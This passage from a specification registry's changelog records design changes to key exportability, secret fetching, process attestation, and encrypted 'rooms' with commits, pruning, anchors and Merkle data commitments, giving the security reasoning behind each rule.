  easy to make twice.

  The member also does not speak to recoverability: a custodian's whole-store
  backup is a different mechanism from an export to a caller. If it did, operators
  would avoid the flag for fear of stranding a key, which would be the opposite of
  the intended effect.

  **`keys/set-exportability/0.1`** changes it. The substance is in Authorization,
  and it is one rule:

  > A consumer **MUST** require strictly stronger authorization to set
  > `exportable: true` on a key that currently carries `false` than it requires to
  > set `false` in the first place.

  That asymmetry is the whole value of the member. A restriction the party who
  imposed it can lift unilaterally protects against accident but not against a
  compromised caller holding that party's credentials — which is the case the
  restriction exists for. Because the directions are checked differently, reaching
  the authority that can impose it does not reach the authority that can remove it.

  What "strictly stronger" is made of is left to the consumer — a second approver,
  an operator with authority the ordinary administrator lacks, a
  re-authentication are all reasonable — because §7.3 item 13 forbids a
  specification from declaring that consent, approval or a step-up is required.
  What this spec constrains is the *relation* between the two entitlements, not
  the mechanism behind either.

  `exportable` is an absolute state, not a toggle, so a producer that retries a
  request whose reply was lost lands where it asked rather than the opposite; the
  task is idempotent and "already in this state" is explicitly not a conflict.
  One of the nine negative fixtures is a `toggle` member, and another is
  `"exportable": "false"` — truthy in several languages, and the most dangerous
  possible misreading of this task.

  Response wraps the record in `key` to match `keys/show` and `keys/create`;
  `keys:notFound` is the family code from the category conventions, and
  `permissionDenied` stays the standard one, named in prose as §3 of those
  conventions requires.

## 0.19.1 — 2026-09-10


### Specifications

- **vta/contexts/secrets**: A service fetches the keys of the DID it operates (#440)

A service the VTA holds an identity for — a mediator, a data-room host, any
  long-running integration — has to hold that DID's private keys to decrypt what
  is addressed to it. It cannot ask per frame, so it fetches them at startup.

  There was no specified way to do that. The one path that worked was
  `vta/seeds/export-mnemonic`, which is unspecced, exports no mnemonic (it is a
  per-key secret export that kept the name of what it was migrated from), and is
  gated on global Admin — so being a service required authority over the whole
  agent, and assembling a bundle meant one call per key.

  This is one request naming one context, one response carrying that context's
  DID and its key material, and one authorization decision about the one thing
  being decided: may this caller act in this context.

  Three things the prose is deliberate about:

  - **The entitlement is scope, not rank.** A service authorised for its own
    context reaches exactly the DID it was provisioned with, and a party with wide
    authority over the recipient is not thereby entitled to any context's keys. A
    consumer implementing this as a privilege level gets it backwards and hands a
    broadly-authorised caller everything, so Authorization says so outright.

  - **Entitlement is checked before existence**, which is what makes `notFound`
    safe to return at all: it is only ever said to a caller already entitled to
    that id, so the pair leaks nothing about ids the caller may not reach.

  - **`secrets` MAY be empty**, and that is a provisioning state rather than a
    failure. A consumer that reports it as an error misreports a context that is
    merely not provisioned yet.

  `proofRequirement.request` is REQUIRED rather than the usual RECOMMENDED: an
  unsigned ask must not be sufficient on a task whose answer is a private key.
  The response is evidentiary in the other direction — it is the recipient's own
  record of what it released, to whom, and when, which is the only durable account
  of a secret leaving.

## 0.19.0 — 2026-09-10


### Specifications

- **process-attestation**: Add a provenance category, tighten the digest floor, drop the duplicated byteLength (#437)

Three review findings from #430 that were left open at merge, resolved
  together because two of them touch the same schema.

  Category. process-attestation and trust-ceremony-receipt both shipped as
  category "framework", which the meta-schema documents as
  "framework-defined meta-tasks (trust-task-error, trust-task-discovery,
  etc.)". Neither is one: framework otherwise holds only reserved
  trust-task-* slugs. Neither is reputation either, which scores a party
  rather than an artifact's history. Adds "provenance" - evidence of how
  an artifact or a flow came to be - and points both specs at it, so
  framework again holds only what its own gloss describes. Per CLAUDE.md
  this is the two-file lockstep change: the enum in spec.meta.schema.json
  and the TT_CATEGORIES entry in website/assets/data.js, which is source
  and is not regenerated by the build.

  Digest floor. The pattern admitted 16 base64url characters, about 96
  bits, below every algorithm in the enum - sha-256 is 43 characters and
  sha-512 is 86. A truncated or algorithm-mismatched digest therefore
  reached a Verifier as a well-formed artifact identifier. The floor is
  now 43. Every digest in the examples and fixtures is already 43, so
  nothing in the registry moves.

  Duplicated byteLength. disclosed.document.byteLength restated
  artifact.byteLength with nothing requiring the two to agree - the exact
  trap the spec calls out a few paragraphs earlier when it declines to
  make the determination a disclosure category. Removed, rather than
  legislated against, so the disagreement is unrepresentable: document now
  carries only what artifact does not. The worked example and the
  disclosure prose are updated to match.

  Breaking. Removing the member drops a field from the generated Disclosed
  type in both libraries, and the digest floor rejects documents that
  previously validated. In place in 0.1 per SPEC 5.2 - both specs are
  draft, so schema and prose may change without notice.

## 0.18.5 — 2026-09-10


### Specifications

- **process-attestation**: Bind the response to the artifact that was asked about (#435)

Verifier conformance pinned the challenge but never the artifact. A
  Holder that holds a receipt for artifact B and none for artifact A could
  answer a request about A with result "attested", artifact B, and a
  genuinely valid receipt for B. Every signature in that exchange
  verifies - the envelope proof is the Holder's, the challenge is the one
  the Verifier sent, and the receipt is authentic under its own
  primitive - so a Verifier implementing exactly the four published rules
  concludes that A was attested. Only the subject was swapped.

  The response prose said artifact "repeats the requested digest", but
  that was descriptive, and nothing on the Verifier side compared it.

  Adds two Verifier rules: reject a response whose artifact does not match
  the one supplied, and do not rely on assessment unless the receipt binds
  that same artifact. The first rejects the response before the receipt is
  fetched; the second catches a response that echoes A faithfully while
  the receipt underneath binds B. Neither is expressible in the payload
  schema, because the request is not in the response document's scope, so
  they are stated as conformance rules and explained in Security &
  Privacy.

  Also makes the Holder's artifact echo normative rather than implied,
  mirroring the existing challenge echo. The schema already requires
  artifact on both result branches, so this constrains no wire shape that
  was previously free.

  Prose only: no schema change, and regenerating both libraries produces
  no diff. In place in 0.1 per SPEC 5.2 - the specification is draft, so
  its prose may change without notice.

## 0.18.4 — 2026-09-10


### Added

- **process-attestation**: Add Process Attestation Trust Task 0.1 (#430)

* feat(process-attestation): add Process Attestation Trust Task 0.1

- **rooms/epoch/commits**: A host relays commits, so a renewal is not O(n) deliveries (#432)

Every epoch change is a commit and every member must apply it or fall out of the
  group. Without somewhere to fetch one from, the only way it reaches a member is
  the owner sending it — O(n) deliveries per renewal, to parties the owner must
  have addresses for, all of which have to be online or have inboxes. A room whose
  members are people with browsers does not have that.

  `rooms/epoch/mint` gains an optional `commit`, published where it is produced:
  minting is the moment the committer holds it, and a separate publish task would
  be a second chance to forget. A room that advances without leaving the commit
  somewhere fetchable **forks** — every member who missed the delivery is left at
  an epoch the room has moved past.

  **A host may relay a commit although it may not relay a Welcome**, and the note
  says so rather than leaving it to be re-derived. A Welcome names the party
  joining, which on `private` is the thing the tier withholds. A commit is
  ciphertext plus a leaf index and names nobody: a host relaying them learns that
  the room moved, which it knew from `epoch`, and that some member is behind, which
  fetching anything already tells it. So it authorises exactly as a record read
  does — a `read` chain, and no host session on `private`.

  Two rules that exist because MLS is strict and the failures are silent:

  - **Ordered, with no gaps.** Commits apply in sequence; one applied out of order
    or over a gap is rejected by the group. A host missing one MUST return the run
    it holds UP TO the gap and stop. A short answer is recoverable; a set with a
    hole in it is a member stuck at an epoch with no explanation.
  - **`roomEpoch` is not `sinceEpoch` plus the count**, and a consumer MUST NOT
    compute it that way. They differ exactly when a commit is missing or a page
    ended early, and that difference is the useful part: a member who applies
    everything served and is still behind knows a delivery is missing rather than
    concluding their own state is broken.

  What it does not do, stated: it does not make a commit REACH an offline member,
  only make one fetchable — a member who never comes back never catches up, and a
  room that removes them is doing the right thing. And it is not a substitute for
  the epoch key chain: a commit moves a member forward, a rung lets them read
  backwards, and a member who applies every commit and fetches no rungs can write
  to the room and read nothing written before they arrived.

  422 specifications against 422 TypeScript and 417 Rust modules, all agreeing.

- **rooms/epoch/prune**: A room decides to stop being able to read its own past (#431)

The verb behind `rooms/create`'s `retentionPolicy`. A room that chose `chained`
  keeps its whole history readable; this is how such a room decides, later and
  deliberately, that some of it should stop being.

  **What is destroyed is the rungs, not the records**, and describing it as
  deleting records would describe something else. A pruned room still holds every
  record and a host still serves them. What is gone is the ability to *derive* the
  keys they were sealed under.

  That cuts both ways and both are easy to get wrong on screen. A member who
  already walked the chain keeps what they derived — a key someone has read is a
  key they have, and nothing here reaches into an agent. A member who joins
  afterwards can never read that span however much authority they are granted: the
  host serves them ciphertext and no key exists to open it. Closer to losing a key
  than to shredding a document.

  `admin`, not `curate` and not `write`. Pruning makes no statement about any
  record, so `curate` is the wrong shape as well as the wrong strength — and every
  member who can write can curate, which would put "end the room's readable
  history" within reach of every writer. It belongs beside `rooms/epoch/mint`,
  being the same class of act.

  `beforeEpoch` at or above the room's current epoch is REFUSED rather than
  performed. `beforeEpoch: currentEpoch` reads like "keep from here" and would drop
  every rung, leaving a member who restarts unable to derive anything below the
  epoch they are handed next — a plausible typo with a consequence nobody would
  choose.

  `earliestRung` reports **reach, not the request**, and a host MUST NOT echo
  `beforeEpoch` into it. A chain can already have a gap, and a prune below one
  changes nothing about how far back a member can actually walk; echoing the
  request would tell an operator they had achieved something they had not.
  `pruned: 0` is a success for the same reason.

  No soft delete, stated as a MUST: a host that kept the rungs would defeat the
  operation while reporting success, and a rung retained "just in case" is a rung
  that can be produced under compulsion — which is the state the owner was trying
  to leave.

  422 specifications against 422 TypeScript and 417 Rust modules, all agreeing.

- **rooms/owner/anchor**: A room writes its own state where a host cannot (#429)

Everything else in this family produces values a host asserts. An anchor is the
  one statement a host does not make, cannot forge, and cannot show two members two
  versions of — because witnesses co-sign the `did:webvh` log entry it rides, so it
  is singular. An anchor that did not ride one would be a value the host could
  equally have made up.

  Three attacks die together and none dies without it: a rolled-back room, whose
  every value is its own; a forked group, which the MLS epoch authenticator catches
  because every member derives it independently and no host can compute it; and
  equivocation about contents, where an anchored root is the copy the host did not
  choose — for **every member at once**, needing neither a gossip channel rooms
  deliberately lack nor durable state in a member's agent.

  **The owner holds one of the three values it publishes**, and getting that wrong
  is what an earlier design note did. `rooms/epoch/mint` answers `{roomId, epoch}` —
  no watermark, and no reason there should be one: minting acts on the epoch, while
  the watermark and the commitment are facts about the room's records, which live at
  the host. So an anchor is assembled from a read, and all three head values MUST
  come from ONE response: a root and a version from two reads can straddle a write,
  and the pair is then individually correct and jointly false.

  That the owner anchors a value the host gave it looks circular and is not. The
  owner does not vouch for the root — it did not compute the tree. The anchor makes
  the root singular and witnessed, which is Certificate Transparency's arrangement
  exactly: the operator's own tree head is what gets published, and gossip is what
  makes equivocation fatal.

  A recipient SHOULD reconcile first and MUST report the outcome, and **MUST NOT
  refuse to anchor on a failed reconciliation.** An owner withholding an anchor
  from a suspect room leaves it with no witnessed statement at all, which is the
  position a misbehaving host benefits from.

  `notWitnessed` is a refusal rather than a warning: an entry nobody co-signed
  looks like an anchor and carries none of the property, which is worse than its
  absence because a member checking it would believe they had checked something.

  The cost is stated where an operator will read it. `vta/webvh/dids/update/1.0`
  needs nothing added, but supplying a document ROTATES the DID's update key and
  refreshes its pre-rotation commitments — so cadence is an operational decision
  rather than only a freshness one.

  Two members ride along, because an anchor nobody reads is a log entry:

  - **`ReadVerification.anchor`** on `rooms/keys/{read,browse}`. The only one of
    those checks a FIRST-TIME reader can make — no history, no peer, no gossip —
    and the only place a **rollback** is visible: a host serving a state older than
    the room's own published statement is `behind`, and nothing else in this family
    catches that. `notChecked` is deliberately not a synonym for `none`: one says
    the room published nothing, the other says nobody looked.
  - **`anchorCadence`** on `rooms/create`, which makes silence legible. A room that
    says `renewal` and has not anchored in ten epochs is telling a member
    something, and a member who did not know what to expect could not have noticed.
    Deliberately not a duration: a room promising "daily" would make a claim its
    owner's availability cannot keep, and a member comparing against a clock would
    read an owner's holiday as a host's misbehaviour.

  Scaffolded with `npm run new-spec`. 422 specifications against 422 TypeScript and
  417 Rust modules, all agreeing; `cargo test --workspace` green.

## 0.18.3 — 2026-09-09


### Added

- **rooms/keys**: Read and browse — a member's agent fetches, checks, and opens (#426)

The last unbuilt piece of the rooms surface, and the missing half of verified
  reads. Both were the same piece, as `data-rooms-read-through.md` works out: the
  console cannot address a host (its carrier drops the recipient, deliberately),
  and a `dataCommitment` is inert without a party that keeps the last root. The
  member's own agent is the answer to both.

  `rooms/keys/read` is four acts that today belong to three parties — mint the
  presentation, ask the host, check what came back, open it. The fourth decides
  where the other three go: the epoch key never leaves the key holder, so a member
  doing the middle two themselves holds a half-verified record in between and
  still makes two more round trips.

  What the recipient checks, and each is stated because each has a way of being
  skipped:

  1. the reply is signed by the host that was ADDRESSED — the proof verifies and
     the proven signer binds to the `host` named, or it is a reply from somebody
     else;
  2. the trace reaches the commitment served BESIDE IT, with the leaf preimage
     reassembled from the response itself — never a root kept from an earlier read;
  3. the root against what the agent has seen at this `headVersion`, which is the
     comparison no other party on the member's side can make.

  **A verdict is never an error**, and `ReadVerification` says so in the shared
  schema rather than in two places. A member's own agent refusing a record because
  the HOST misbehaved punishes the member for somebody else's act, and locks them
  out of the room holding the records that would show what happened. The
  consequence belongs on the write path. `priorRoots` is REQUIRED so an agent that
  keeps no history has to answer `notChecked` rather than omit the question —
  which is not a synonym for `noneHeld`: one says nothing was found, the other
  says nothing was looked for.

  `rooms/keys/browse` carries the check that only a listing can do. A reader
  cannot recompute a root from a listing — a leaf commits to a whole record and a
  listing returns a projection — but it can COUNT, and a host that omits a record
  while committing to a tree holding it contradicts itself inside one exchange,
  with no second party and no anchor. The condition is narrow and stated: no
  prefix, no `sinceVersion`, and `complete: true`. `complete` exists because a
  page bound and a withheld record produce the same shorter array, and a consumer
  that could not tell them apart would either cry wolf on every paged listing or
  learn to ignore the one that mattered.

  Both specs say the part that decides whether any of this works: *serve reads,
  refuse writes* is a rule nobody would guess, so an adverse verdict MUST be
  surfaced in words naming what was observed rather than as a status colour. A
  member who dismisses an icon here is a member who later reads a refused write as
  their own agent malfunctioning, and a detection attributed to the wrong party is
  worse than no detection.

  Scaffolded with `npm run new-spec`. Both generators re-run: 421 specifications
  against 421 TypeScript and 416 Rust modules, all agreeing; `cargo test
  --workspace` green.

## 0.18.2 — 2026-09-09


### Specifications

- **rooms/records/list**: A root names no state, so give it a tree head (#422)

`dataCommitment` shipped as a bare root, and the section explaining what it is
  worth ended:

      A host that shows two members two different roots for the same room has
      been caught, and cannot claim a transient.

  That is false. A room moves — every put, curate and retraction changes the tree —
  so two roots taken at two moments differ for the most ordinary reason there is. A
  host shown to have served two different ones answers *there was a write between
  your reads*, and with a bare root nothing contradicts it. The comparison this
  member exists for could not be performed by anybody.

  The error came from taking half of the analogy the same paragraph draws.
  Certificate Transparency does not have this problem because **an STH is a root
  and a tree size**; this family shipped the root and dropped the rest.

  So two members travel with it, both from the snapshot the root was taken over:

  - `headVersion` — the room's highest assigned record version. A version advances
    on exactly the mutations that change the tree, so it names the *state* the root
    describes. Two roots at the same `headVersion` that differ is a host caught,
    with no write to attribute the difference to; two at different ones are two
    moments and a reader must draw nothing from them.
  - `recordCount` — how many records the room held, tombstones included. A reader
    cannot recompute the root from a listing (a leaf commits to a whole record and
    a listing returns a projection), but it can **count**: a host that omits a
    record from a complete unfiltered listing while committing to a tree holding it
    contradicts itself inside one response, with no second party and no anchor.

  Both OPTIONAL in exactly the sense the root is — a host maintaining no tree
  asserts none of it. A host serving `dataCommitment` SHOULD serve both, and a
  reader receiving a root without them MUST NOT compare it against another root.
  Such a root is still usable against a witnessed anchor, where the epoch pins the
  state, which is why it is not simply refused.

  A host can understate both together. That is the point rather than a hole: the
  omission stops being silence and becomes a specific claim about how many records
  the room holds and how far it has been written — which any other member's view,
  and any writer's signed put acknowledgement (vti #1334/#1335), contradicts
  directly. Making an omission attributable is the whole of what this machinery
  buys; it never claimed to make one impossible.

  Not a timestamp: a time is host-asserted and unverifiable, and two roots a second
  apart are not evidence of anything while two roots at one version are.

  `checkCommittedRecordMirror` — added last change — caught both new members on the
  first build and named the two ways to resolve it. That is the guard doing the job
  it was written for, on a question nobody would have got from reading two files.



  Amended after checking how a host would actually compute it: `headVersion` is
  the highest version among the records the root **covers**, derived from the same
  set, and NOT read from the room's own `next_version` counter.

  The two agree for any host that has never erased a record. They are not
  interchangeable, because a root and a counter are *two reads*, and two reads are
  not a snapshot. A write landing between them labels a root with a version from a
  different moment — so two honest members end up holding roots over different
  trees under one version, which reads as equivocation and is not. **A false
  accusation discredits the mechanism rather than the host**, which is the worst
  outcome available here, and it is the same reasoning that put the root and its
  trace in one scan.

  Ordering the two reads does not help, in either direction: whichever is taken
  first, a write in the gap admits a pair that is individually correct and jointly
  false. Only deriving both from one read closes it.

  Stated corollary: a host that **erases** a record — as distinct from retracting
  it, which leaves a tombstone in the tree — moves the root without necessarily
  moving this value. `vti_rooms::storage::purge_record` exists and today has no
  caller outside its own tests, so nothing exposes it; a family that exposes one
  owes this definition another look.

## 0.18.1 — 2026-09-09


### Specifications

- **rooms/records/get**: Traces, and the leaf preimage they need (#419)

A commitment lets a reader catch a host that equivocates. A trace is what proves
  a *particular* record sits under a particular root. `trace` is that member, on
  the single-record read.

  Adding it exposed a defect in the commitment already shipped. `DataCommitment`
  described its leaf as "`RecordMetadata` plus its stored content" — exact-sounding
  and not reproducible. `RecordMetadata` is the projection a listing returns: it
  renders `updatedAt` as a timestamp, lifts `epoch` to the top level, carries
  `title` and `description` pulled out of an `open` room's body, and has no
  `pinned` at all. A host hashing what it stores and a reader hashing that
  projection reach different roots, and nothing said which one counted. That was
  survivable while the only use was comparing two roots from the same
  implementation; a trace has to be computable by someone else.

  So the preimage is pinned exactly, as `CommittedRecord`, and it is defined to
  *be* this response payload with `dataCommitment`, `trace` and `ext` removed.
  Reassembly is a deletion rather than a reconstruction, and no copy of the
  ciphertext is carried twice — to be paid for on every read, and to disagree with
  itself on the read where it mattered.

  `status`, `updatedAt`, `pinned` and `author` are added to the response because
  they are committed, and a response omitting them was one no reader could hash.
  They are OPTIONAL so this stays non-breaking for a published 0.1;
  `dependentRequired` makes `status`, `updatedAt` and `dataCommitment` mandatory
  wherever `trace` is present, which is the only place their absence can do harm.
  `author` is a new disclosure on this task — `rooms/records/list` already returns
  it on `open` and `attributed`, so the family withheld nothing, but a
  single-record read now names the writer where before it did not.

  Two things stated rather than left to be discovered:

  - A trace binds a record to a root and says nothing about whether that root is
    the room's. A reader that verifies one against a root the same host handed it
    a moment earlier has checked the host's arithmetic and nothing more.
  - A listing cannot be reconciled against the root at all, not even a complete
    one: a leaf commits to a whole record and a listing returns a projection
    without the body. Reconciliation means reading the records.

  Host-visible break, though not a library one. A host that implemented the old
  wording literally computes a different root than this requires; the generated
  libraries gain only additive surface — `RecordTrace`, and optional members on a
  `#[non_exhaustive]` struct — and reject nothing they used to accept.

  `checkCommittedRecordMirror()` in the registry build guards the one hand-kept
  correspondence this introduces: CommittedRecord's members against the get
  response's, by name. Verified non-vacuous — removing `status` from the response
  fails the build, naming the member and both ways to fix it.

## 0.18.0 — 2026-09-09


### Fixed

- **rooms/owner/issue-authority**: `validUntil` is REQUIRED; 0.2 requires it (#418)

`0.1` typed `validUntil` as optional, so a caller could ask this task for a
  grant that never lapses. DTG Core Credentials requires the property on every
  authority credential, and states the reason: "Unlike the base structure,
  `validUntil` is REQUIRED for a VAC … nothing about the subject's current
  standing is consulted when a VAC is verified, so authority that does not expire
  is authority nobody can withdraw by waiting."

  So `0.1` described a request no conforming implementation could honour. An
  issuer refuses to build the credential; a verifier refuses a chain link that
  carries no expiry. A grant minted without one would have failed at its first use
  at a host, for a reason the holder could not act on.

  This bites hardest here because the task mints a chain ROOT. A root is the grant
  nothing else can withdraw — there is no status list consulted at verification
  and no membership check behind it — so for a root, expiry is not one of several
  ways a grant ends. It is the only one that works without the room reissuing or
  revoking.

  ## No default, deliberately

  A consumer MUST NOT substitute one for an absent value. How long a room's
  authority should last is the owner's judgement about their own room, and a
  recipient that picked a lifetime would be making that judgement silently, in the
  one place the owner cannot see it. Refusing puts the choice back where it
  belongs. A caller with no view should say so with a short value rather than by
  omission — and a shorter value is always safe, since attenuation may only
  narrow, so the root's lifetime is the ceiling on everything derived from it.

  ## Also here

  `0.1` is retired, superseded by `0.2`.

  Found while bumping `verifiable-trust-infrastructure` to dtg-credentials 0.9,
  where `new_vac` stopped accepting an `Option` — the library making the rule
  structural is what surfaced a registry spec that had been out of step since
  Working Draft 02. The generated `0.2` binding types `valid_until` as a plain
  `DateTime`, so the consumer compiles against 0.9 unchanged once it re-pins.

  Sibling specs were checked and are correct as they stand: `issue-membership`
  mints a VMC and `invite` mints a VIC, where the base structure applies and an
  optional `validUntil` is right. This is the only rooms spec that mints a VAC.

  Bindings regenerated; library versions untouched per RELEASING.md.

- **rooms/keys/present**: `audience` and `nonce` could never work; 0.2 removes both (#415)

## 0.17.11 — 2026-09-09


### Specifications

- **rooms/records**: A data commitment on the read responses (#411)

Second of the verified-reads pieces (#1343's order: the store — merged as
  vti#1346 — then the commitment on read responses, then traces).

  A listing has no completeness property of its own. Records are signed and
  room-bound, so a host cannot forge, alter or relocate one; omitting one from
  a response costs nothing and looks like a room that never held it.
  `dataCommitment` turns that silence into something checkable.

  **The construction is normative**, in the shared schema, because two hosts
  computing different roots over the same room make every comparison
  meaningless. Sorted by key in unsigned byte order; leaf
  `SHA-256(0x00 || JCS(record))`; node `SHA-256(0x01 || left || right)`; an
  odd node promoted and never duplicated — duplicating makes a tree of n
  leaves collide with one of n+1 whose last is repeated; an empty room commits
  to `SHA-256("")` rather than zeroes, since zeroes are what an uninitialised
  buffer looks like.

  The leaf covers the whole record, not its body: a host that could flip
  `status` to retracted, move `pinned`, or rewrite `author` on an attributed
  room rewrites what the room means without touching a byte of ciphertext. The
  plaintext is never involved — a sealed-tier host commits to the ciphertext
  it actually stores.

  Three things the prose says out loud because each has a plausible wrong
  reading. **A commitment read once proves nothing** — it is the host's own
  assertion, and becomes evidence only compared against a root the host did
  not choose for the reader: one given another member, one given earlier, or a
  witnessed anchor. **It is OPTIONAL**, because a host maintaining no tree
  cannot honestly assert a root and its absence is itself informative; a
  consumer MUST NOT read absence as failure or presence as proof. **It commits
  to the whole room, never the page** — a page-scoped root is satisfied by
  construction and could never fail, which would let a member feel checked
  while checking nothing.

  It is evidence at all only because responses are signed (SPEC §7.3 item 7,
  implemented in vti#1334/#1335). An unsigned root is a number from nobody in
  particular, and a host could deny having said it.

## 0.17.10 — 2026-09-09


### Added

- **persona/correlation**: Say whether a link crosses a part of the holder's life (#408)

Additive members on `persona/correlation/analyze/1.0`: `crossesFacets` and
  `facetIds` on a finding, `facetId` on each `sharedWith` location.

  **Severity is how linkable. Facets are whether the holder minds.** Two axes,
  kept apart, because collapsing them loses whichever one is inconvenient.

  `severity` is a fact about the value and the proof beneath it — a credential
  presented whole links every verifier that sees it, and that is true whatever
  the holder intended. `crossesFacets` is a fact about the holder's own
  arrangement: a work email in every work profile is linkage they built on
  purpose, and a consumer that alarms on it teaches them to dismiss alarms,
  which costs them the one that matters.

  So the spec is explicit that a maintainer **MUST NOT** reduce severity, or
  omit a finding, because a linkage stays inside one facet. The linkage is
  real either way — two verifiers who see both profiles link the holder
  regardless of which part of their own life they filed each under — and a
  severity that softened on intent would report a false all-clear about
  something a counterparty can still do.

  **Absent is unknown, not false.** A maintainer without facets omits all
  three rather than emitting `crossesFacets: false`, because `false` asserts
  the holder keeps these identities in one part of their life and an
  implementation with no facets has made no such finding.

  **An unarranged profile is not a second facet.** `crossesFacets` is true
  only where two or more DISTINCT facets appear; otherwise every holder who
  has arranged one part of their life and not the rest would see a crossing on
  everything they own.

  **No facet NAME crosses.** The caller holds the facet records and can
  resolve an identifier; the name is the member of a facet worth protecting,
  and this response already carries the linkage map.

  Bindings regenerated per CONTRIBUTING-SPECS.md; no version bump or CHANGELOG
  entry (release-plz owns both). Rust workspace builds --all-features;
  trust-tasks-ts 79/79.

## 0.17.9 — 2026-09-09


### Added

- **persona/facet**: A named part of a life, and what belongs to it (#405)

* feat(persona): facet — a named part of a life, and what belongs to it

  A holder who uses this model for a while does not end up with three
  profiles. They end up with twenty — one per site, one per counterparty, one
  made once and no longer explicable — and a flat list of twenty is a list
  nobody reads. A facet is the arrangement over them: Work, Home, Play, and
  whatever else a particular life has in it.

  Three tasks: `put`, `list`, `delete`, all agent-scoped like the pool and the
  profiles they group.

  **Why a Trust Task and not a client preference.** A grouping kept in a
  browser's local storage is a grouping the holder's phone does not have. It
  also tells the maintainer something it cannot otherwise know — that two
  profiles are, to the holder, parts of one life — which turns a linkage
  report from a list of every shared value into a list of the ones crossing a
  boundary the holder actually drew.

  **Membership lives on the facet, not on the attribute.** The obvious
  alternative is a `facetId` member on `persona/attribute/put`, and it is the
  wrong shape for a mechanical reason: that task REPLACES the attribute, and a
  well-behaved consumer does not hold the values it would have to resend —
  `attribute/list` withholds the plaintext of anything resolving to
  `sensitivity: high` unless asked for by name. So such a consumer either
  requests every sensitive value it holds in order to perform an arrangement
  that has nothing to do with values, or sends a put without one and silently
  destroys them. One record on the facet has neither problem.

  **A profile belongs to at most one facet; an attribute may belong to
  several.** The first because a facet is where a consumer reads a profile's
  colour from and two answers is no answer — refused with
  `faceAlreadyPlaced`, whose details name the facet already holding it so a
  producer can offer to move rather than guess. The second because a mobile
  number is genuinely part of both a working life and a home one.

  **`colour` carries a NAME, never a literal.** A hex value cannot be legible
  in a terminal, a light theme and a dark one at once, so a stored one is
  wrong somewhere and the holder cannot know where; and a consumer that
  reserves colours to mean something must be able to keep a decorative choice
  out of that channel, which it can do with a closed set and cannot do with an
  arbitrary value. The eight are distinguishable and none is named for
  success, warning or danger.

  **A facet is an arrangement, not a container.** Delete removes the word and
  the statement about what belonged to it; every profile and attribute
  survives. There is deliberately no `cascade` member — an arrangement that
  could take its members with it is a folder, and a holder who reads it as one
  is right to fear it. `releasedFaces` reports what now belongs nowhere.

  **It never crosses into a trust context.** A facet is the holder's own
  statement that two identities belong to the same part of one life, which is
  exactly the join multiple personas exist to deny a verifier. MUST NOT appear
  in a materialised projection, a disclosure, or any document a verifier
  receives.

  `FacetColour` is added to the persona `_shared` definitions so `put` and
  `list` resolve the same enum; cross-spec `$ref`s outside `_shared` do not
  resolve in this build.

## 0.17.8 — 2026-09-08


### Added

- **rooms**: Let a member's own agent reach a room's host for them (#402)

Two tasks, one reason: **the surfaces people actually use cannot reach a
  room's host.** A browser extension or a phone holds a channel to its own
  agent and to no third party, so every host-served room verb is unreachable
  from them — not refused, not degraded, simply unaddressable.

  `rooms/keys/backfill` collapses present → `rooms/epoch/chain` → store into
  one act performed by the party that can perform all three. The member's key
  holder already has the credentials, already mints the presentation, and
  already holds the group state the rungs extend; the only hop it was missing
  was the one the member could not make either. It presents `read` and no
  more — reading a room and reading the parts written earlier are the same
  act — bound to the named host as audience, which is what makes a
  caller-supplied host safe: the presentation is useless anywhere else, and
  the caller is already a member.

  The response carries three numbers because there are three ways it ends,
  and they are not restatements of each other. Nothing served means the
  history begins there or was severed before this member joined. Rungs served
  with the reach unmoved means they sit below a gap — early rather than
  wrong, and a consumer MUST NOT discard them. A consumer reporting only what
  arrived would say "12 rungs stored" over a room that still cannot open a
  word of its history.

  `rooms/owner/register` is `rooms/create` performed by the agent, and it
  closes a half-finished state that is worse than a failure: minting the
  room's identity is the agent's own work and succeeds, so a surface that
  cannot then register it leaves an owner holding a DID and a signing key for
  a room that exists nowhere — real, unrecoverable, and now theirs to keep
  safe by hand. The order is unchanged and still forced: identity first, then
  a host is told about a room that already exists, because a host that named
  the room would be a host the room could not leave.

  Both echo what the recipient actually reached rather than what the caller
  asked for, and both store nothing: a key holder holds custody, not a
  hosting register, and a remembered host is a value that goes stale the
  moment a portable room moves.

## 0.17.7 — 2026-09-08


### Added

- **rooms/owner**: Mint the credentials that make a room joinable (#401)

The piece the design note calls "Library only": nothing served "issue this
  member a VMC and a VAC", so an owner minted them by hand with dtg-credentials
  and no surface could create a room and add people to it.

  Three tasks, each signing AS the room with a key the owner's key holder holds:

    invite            a VIC — joining is consent, and this is the artefact
    issue-membership  the VMC a member presents on every operation
    issue-authority   a VAC chain root: read / write / curate / admin

  ## Two design calls worth recording

  **The key is named, not looked up.** Nothing maps a DID to the key it was minted
  with, and inventing that mapping would add a lifecycle to get wrong — one that
  can go stale, be rebuilt incorrectly, or disagree with the DID document after a
  rotation. A wrong key produces a credential that fails to verify against the
  room's DID document, which is loud and at first use. It also matches the grain:
  did:webvh creation already takes an explicit signing_key_id.

  **Three tasks, not four.** A DTG membership credential is half of a pair, and the
  member issues the other half. Room authorization verifies only the grant half —
  `vti_rooms_dtg` compares the presented membership's subject against the chain
  root and never looks for an acknowledgement — so a room is joinable without one.
  Stated in issue-membership rather than left for someone to discover.

  ## Authorization is the key gate and nothing else

  These tasks do not check that the caller is the room's owner. "Owner" is a fact
  about the room's DID controller, and a key holder is not a DID resolver.
  Controlling the signing key and controlling the DID are the same thing while the
  key is the one the document names — and when they have come apart, the credential
  minted here simply fails to verify. The VTA already gates key naming by context,
  with a resource-bound policy limit that binds super-admins too.

  ## The recipient keeps nothing

  No roster, no issuance log. A room's membership and authority live in the
  credentials themselves, so the owner is the only party who knows what they
  issued — which is invariant I1 working, not a gap.

  Seventeen negative-space fixtures. The sharpest is issue-membership refusing a
  `role` in place of a subject: a room that admitted a role would be a room whose
  membership its host could compute.

- **rooms/keys**: Seal and list, so a client can write a sealed room and find one (#399)

Two gaps that between them make a room UI impossible, both in the family that
  exists so keys never leave the key holder.

  ## seal — the mirror of open

  A client can read a sealed room and cannot write to one. Sealing needs the
  epoch's storage key, the key never leaves the key holder by design, and nothing
  asked the key holder to seal on a caller's behalf — so every writing surface for
  an `attributed` or `private` room had to *be* the key holder. `pnm rooms put`
  says so in its own help: "open rooms only".

  Plaintext in, ciphertext out, key stays put. It does not write: the caller takes
  the result to a host and presents its own authority there. Sealing and being
  allowed to store are different questions asked of different parties — the key
  holder knows the key and nothing about the room's ACL; the host knows the
  credentials and cannot read a byte.

  `version` is an input because the associated data commits to it. The host
  assigns versions, so a writer does not know it at sealing time; this takes the
  version the writer INTENDS, and a caller that lets the host assign a different
  one finds the record does not open. That is the correct failure — accepting
  whatever came back would mean the binding commits to nothing.

